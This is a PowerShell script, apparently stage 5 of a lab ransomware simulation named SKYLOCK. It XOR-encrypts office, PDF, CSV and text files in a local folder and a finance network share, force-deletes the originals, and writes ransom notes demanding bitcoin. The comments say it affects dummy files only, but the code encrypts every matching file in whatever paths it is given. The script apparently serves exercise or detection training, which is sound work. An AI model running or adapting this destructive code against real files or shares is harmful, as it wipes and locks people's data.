# ============================================================
# 5단계 — .SKYLOCK 랜섬웨어 모사 (A5-05)
# ============================================================
# SKY-PC01 + \\SKY-FS01\Finance 에서 실행 (D-54)
#
# 동작: XOR 가역 암호화 + 확장자 .SKYLOCK 변경 + 랜섬노트 생성
# 대상은 더미 파일만 (하드코딩). 복호화 키 0x5B (D-56, S-08)
#
# 원복: 05-restore-extensions.ps1
# ============================================================

param(
    [string]$TargetDir = "C:\Users\Public\Documents\결산",
    [string]$ShareDir  = "\\SKY-FS01\Finance"
)

$XorKey = 0x5B

Write-Host "=============================================="
Write-Host " 5단계: .SKYLOCK 랜섬웨어 모사"
Write-Host " 대상: $TargetDir, $ShareDir"
Write-Host " 모드: XOR 암호화 (키 0x$($XorKey.ToString('X2')), D-56)"
Write-Host "=============================================="

$Extensions = @("*.xlsx", "*.docx", "*.pdf", "*.csv", "*.txt")
$Encrypted = @()

foreach ($Dir in @($TargetDir, $ShareDir)) {
    if (-not (Test-Path $Dir)) {
        Write-Host "[!] 경로 없음, 스킵: $Dir"
        continue
    }

    Write-Host ""
    Write-Host "[$Dir]"
    foreach ($Ext in $Extensions) {
        Get-ChildItem -Path $Dir -Filter $Ext -File -ErrorAction SilentlyContinue | ForEach-Object {
            $Bytes = [System.IO.File]::ReadAllBytes($_.FullName)
            for ($i = 0; $i -lt $Bytes.Length; $i++) {
                $Bytes[$i] = $Bytes[$i] -bxor $XorKey
            }
            $NewName = $_.FullName + ".SKYLOCK"
            [System.IO.File]::WriteAllBytes($NewName, $Bytes)
            Remove-Item -Path $_.FullName -Force
            $Encrypted += [PSCustomObject]@{
                Original  = $_.FullName
                Encrypted = $NewName
                Size      = $Bytes.Length
                Time      = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
            }
            Write-Host "  [SKYLOCK] $($_.Name) -> $($_.Name).SKYLOCK ($($Bytes.Length) bytes)"
        }
    }
}

# 랜섬노트 생성
$NoteContent = @"
=== SKYLOCK RANSOMWARE ===

Your files have been encrypted by SKYLOCK.
All important documents have been locked with military-grade encryption.

To recover your files, contact us at:
  skylock_support@onion.example

Payment: 5 BTC to bc1q_SIMULATED_ADDRESS_LAB_ONLY

=== SKYLOCK RANSOMWARE ===
"@

foreach ($Dir in @($TargetDir, $ShareDir)) {
    if (Test-Path $Dir) {
        $NotePath = Join-Path $Dir "README_SKYLOCK.txt"
        $NoteContent | Out-File -FilePath $NotePath -Encoding utf8
        Write-Host ""
        Write-Host "  [NOTE] $NotePath"
    }
}

$LogPath = Join-Path $env:TEMP "skylock_rename_log.csv"
$Encrypted | Export-Csv -Path $LogPath -NoTypeInformation -Encoding utf8
Write-Host ""
Write-Host "=============================================="
Write-Host " 완료: $($Encrypted.Count)개 파일 XOR 암호화"
Write-Host " 복호화 키: 0x$($XorKey.ToString('X2'))"
Write-Host " 원복 로그: $LogPath"
Write-Host " 원복 명령: .\05-restore-extensions.ps1"
Write-Host "=============================================="
